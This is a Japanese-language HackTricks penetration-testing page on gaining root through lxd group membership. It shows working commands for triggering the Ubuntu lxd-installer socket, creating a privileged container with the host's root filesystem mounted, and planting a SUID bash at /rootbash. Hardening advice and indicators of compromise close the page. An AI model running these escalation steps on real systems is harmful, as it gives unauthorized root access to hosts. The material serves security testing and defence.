# <span class="translation-source-anchor" id="lxdlxc-group---権限昇格"></span><span class="translation-source-anchor" id="lxdlxc-group---privilege-escalation"></span>lxd/lxc グループ - 権限昇格

{{#include ../../../banners/hacktricks-training.md}}

ホストの LXD 管理グループ（通常は _**lxd**_）に所属すると、デーモンを完全に制御できるため、root 権限を得る経路となる可能性があります。<sup>[[1]](#references)</sup> これは、[ランタイム制御ソケット](../../containers-namespaces/container-security/runtime-api-and-daemon-exposure.md)や[書き込み可能なホストマウント](../../containers-namespaces/container-security/sensitive-host-mounts.md)について説明したものと同じ信頼境界の問題です。つまり、現在のプロセスがすでにコンテナ内にいなくても、管理 API へのアクセスだけで十分な場合があります。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ubuntu-lxd-installer-によるソケットアクティベーション"></span><span class="translation-source-anchor" id="ubuntu-lxd-installer-socket-activation"></span>Ubuntu `lxd-installer` ソケットのアクティベーション

LXD snap が存在しないというだけで、`lxd` グループへの所属が無害だと思い込まないでください。Ubuntu Server 24.04 以降では、あらかじめ組み込まれている `lxd-installer` パッケージが、モード `0660` の `/run/lxd-installer.socket` を `root:lxd` として公開します。このソケットに接続すると、root として `lxd-installer@.service` が起動し、sudo パスワードも polkit による認証も必要とせずに LXD snap がインストールされます。また、ラッパーの一部のバージョンでは、標準入力が TTY でない場合に確認プロンプトも省略されます。<sup>[[10]](#references)[[11]](#references)</sup>

アカウントのグループ所属と、ソケットによって起動されるサービスの両方を確認します。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
id -nG
getent group lxd
stat -c '%A %U:%G %n' /run/lxd-installer.socket
systemctl cat lxd-installer.socket lxd-installer@.service
```

認可された `lxd` グループのテストでは、通常の `lxc` ラッパーを介してインストーラーを起動することも、ソケットに直接接続することもできます。後者から、実際の認可境界はラッパーのプロンプトではなく、Unix ソケットの ACL であることがわかります。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
python3 -c 'import socket; s=socket.socket(socket.AF_UNIX); s.connect("/run/lxd-installer.socket"); s.send(b"x"); s.recv(1)'
lxc version
```

デーモンが利用可能になったら、以下の特権コンテナ手法に進みます。<sup>[[10]](#references)[[11]](#references)</sup>

## <span class="translation-source-anchor" id="インターネットなしでの悪用"></span><span class="translation-source-anchor" id="exploiting-without-internet"></span>インターネットを使わずに悪用する

### <span class="translation-source-anchor" id="method-1"></span>方法 1

信頼できるリポジトリから、LXD で使用する Alpine イメージをダウンロードできます。
Canonical の LXD イメージサーバーでは、日次ビルドが公開されています: [https://images.lxd.canonical.com/images/alpine/3.18/amd64/default/](https://images.lxd.canonical.com/images/alpine/3.18/amd64/default/)
最新のビルド（ディレクトリ名は日付です）から **lxd.tar.xz** と **rootfs.squashfs** の両方を取得してください。<sup>[[8]](#references)</sup>

または、[プロジェクトの手順](https://github.com/lxc/distrobuilder)に従って、マシンに distrobuilder をインストールできます。<sup>[[4]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
# Install requirements
sudo apt update
sudo apt install -y golang-go gcc debootstrap rsync gpg squashfs-tools git make build-essential libwin-hivex-perl wimtools genisoimage    

# Clone repo
mkdir -p $HOME/go/src/github.com/lxc/
cd $HOME/go/src/github.com/lxc/
git clone https://github.com/lxc/distrobuilder

# Make distrobuilder
cd ./distrobuilder
make

# Prepare the creation of alpine
mkdir -p $HOME/ContainerImages/alpine/
cd $HOME/ContainerImages/alpine/
wget https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml

# Create the container - Beware of architecture while compiling locally.
sudo $HOME/go/bin/distrobuilder build-incus alpine.yaml -o image.release=3.18 -o image.architecture=x86_64
```

**incus.tar.xz**（Canonical のイメージサーバーからダウンロードした場合は **lxd.tar.xz**）と **rootfs.squashfs** をアップロードし、イメージをインポートしてコンテナを作成します。<sup>[[2]](#references)[[3]](#references)[[5]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
lxc image import lxd.tar.xz rootfs.squashfs --alias alpine

# Check the image is there
lxc image list

# Create the container
lxc init alpine privesc -c security.privileged=true

# List containers
lxc list

lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
```

> [!CAUTION]
> このエラー _**エラー: ストレージプールが見つかりません。新しいストレージプールを作成してください**_ が表示された場合は、\
> **`lxd init`** を実行してデフォルトのストレージプールを設定し、前のコマンド群を**再実行**してください。<sup>[[2]](#references)</sup>

最後に、コンテナを起動し、ホストのファイルシステム上で root シェルを開きます:<sup>[[1]](#references)[[2]](#references)</sup>

```bash
lxc start privesc
lxc exec privesc /bin/sh
[email protected]:~# cd /mnt/root #Here is where the filesystem is mounted
```

この特権インスタンスでは UID 0 が再マッピングされないため、マウントされたホストのルートを通じて、ホスト所有の SUID ペイロードを作成できます。これにより、オペレーターをコンテナのシェルに留めるのではなく、コンテナからホストへのピボットが完了します：<sup>[[10]](#references)[[11]](#references)</sup>

```bash
# From the host, write the payload through the privileged container
lxc exec privesc -- /bin/sh -c 'cp /mnt/root/bin/bash /mnt/root/rootbash && chmod 4755 /mnt/root/rootbash'

# Execute on the host; -p prevents bash from dropping the SUID-derived EUID
/rootbash -p
id
```

ペイロードはSUIDを有効にするファイルシステム上に配置します。独立した`/tmp`は一般に`nosuid`でマウントされており、ホストの`/`を非再帰的にバインドした場合、その配下に現れないことがあります。そのため、この証明にはホストのルートファイルシステム上の`/rootbash`のようなパスのほうが確実です。<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="method-2"></span>方法 2

Alpineイメージをビルドし、フラグ`security.privileged=true`を指定して起動します。これにより、コンテナのrootがホストのrootにマッピングされます。その後、`/`をマウントすると、コンテナ内にホストのファイルシステムが公開されます。<sup>[[1]](#references)[[7]](#references)[[9]](#references)</sup>

```bash
# build a simple alpine image
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder
sed -i 's,yaml_path="latest-stable/releases/$apk_arch/latest-releases.yaml",yaml_path="v3.8/releases/$apk_arch/latest-releases.yaml",' build-alpine
sudo ./build-alpine -a i686

# import the image
lxc image import ./alpine*.tar.gz --alias myimage # It's important doing this from YOUR HOME directory on the victim machine, or it might fail.

# before running the image, start and configure the lxd storage pool as default
lxd init

# run the image
lxc init myimage mycontainer -c security.privileged=true

# mount the /root into the image
lxc config device add mycontainer mydevice disk source=/ path=/mnt/root recursive=true
```

## <span class="translation-source-anchor" id="host-wide-apparmor-side-effect"></span>ホスト全体に影響する AppArmor の副作用

LXD snap を起動すると、`/run/sysctl.d/zz-lxd.conf` が書き込まれ、`kernel.apparmor_restrict_unprivileged_userns` と `kernel.apparmor_restrict_unprivileged_unconfined` の両方が `0` に設定されることもあります。これにより、すべてのローカルユーザーに対する Ubuntu の非特権ユーザー名前空間の制限が弱まるため、ホストを評価する際は、LXD を有効にする前後の値を記録してください。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
cat /run/sysctl.d/zz-lxd.conf 2>/dev/null
sysctl kernel.apparmor_restrict_unprivileged_userns \
       kernel.apparmor_restrict_unprivileged_unconfined
```

## <span class="translation-source-anchor" id="audit-and-hardening"></span>監査と強化

`lxd` グループへの所属は、root 権限の付与として扱ってください。不要なメンバーを削除すると、新しいログインセッションから反映されます。`lxd-installer` を完全に削除するか、そのソケットをマスクしても、オンデマンドでのインストール経路がなくなるだけで、インストール済みの LXD デーモンにすでにアクセスできるユーザーを制限することは**できません**。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
getent group lxd
sudo gpasswd -d <user> lxd

# Only if on-demand LXD installation is not required
sudo systemctl mask --now lxd-installer.socket
# or: sudo apt purge lxd-installer
```

侵害を示す有用な指標には、`security.privileged=true` の LXD インスタンス、`source` が `/` のディスクデバイス、`/run/lxd-installer.socket` への予期しない接続、新たな SUID ファイル、上記の AppArmor sysctl 値が `1` から `0` に変化することが含まれます。<sup>[[10]](#references)[[11]](#references)</sup>

```bash
lxc list
lxc config show <instance> --expanded
find / -xdev -type f -perm -4000 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [LXD のセキュリティを強化する方法](https://canonical.com/lxd/docs/latest/howto/security_harden/)
- [2] [LXD コンテナと仮想マシン](https://ubuntu.com/server/docs/how-to/virtualisation/lxd/)
- [3] [イメージをコピーしてインポートする方法](https://canonical.com/lxd/docs/latest/howto/images_copy/)
- [4] [distrobuilder](https://github.com/lxc/distrobuilder)
- [5] [distrobuilder でイメージをビルドする方法](https://github.com/lxc/distrobuilder/blob/main/doc/howto/build.md)
- [6] [Alpine イメージ定義](https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml)
- [7] [lxd-alpine-builder ビルドスクリプト](https://raw.githubusercontent.com/saghul/lxd-alpine-builder/master/build-alpine)
- [8] [LXD イメージサーバー](https://images.lxd.canonical.com/)
- [9] [タイプ: disk](https://canonical.com/lxd/docs/latest/reference/devices_disk/)
- [10] [STAR Labs による LXD グループの権限昇格に関するレポートと PoC](https://github.com/star-sg/lxd-group-privesc-report)
- [11] [新しいボトルに入った古いワイン: 10年前の LXD グループによる root 権限昇格が再武装](https://starlabs.sg/blog/2026/06-old-wine-in-a-new-bottle-a-decade-old-lxd-group-root-re-armed)

{{#include ../../../banners/hacktricks-training.md}}
